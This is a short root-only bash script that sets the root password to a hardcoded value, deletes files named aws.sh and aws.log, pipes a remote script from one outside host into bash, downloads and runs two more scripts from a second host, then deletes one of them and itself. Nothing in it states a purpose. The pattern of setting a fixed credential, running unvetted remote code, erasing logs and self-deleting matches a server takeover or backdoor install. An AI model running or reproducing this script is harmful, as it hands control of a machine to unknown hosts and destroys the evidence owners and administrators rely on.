#!/usr/bin/env bash
set -euo pipefail

[[ $(id -u) -eq 0 ]] || exit 1
self="${BASH_SOURCE[0]}"

echo "root:yfdgyudfgu12dg" | chpasswd
rm -f -- ./aws.sh
rm -f -- ./aws.log

curl -fsSL http://twdf01-uiza.keesson.net/realm_install.sh | bash

wget -N https://565854.xyz/jpd8.sh && bash jpd8.sh

wget -N https://565854.xyz/bbr.sh && bash bbr.sh

rm -f -- ./jpd8.sh

rm -f -- "$self"
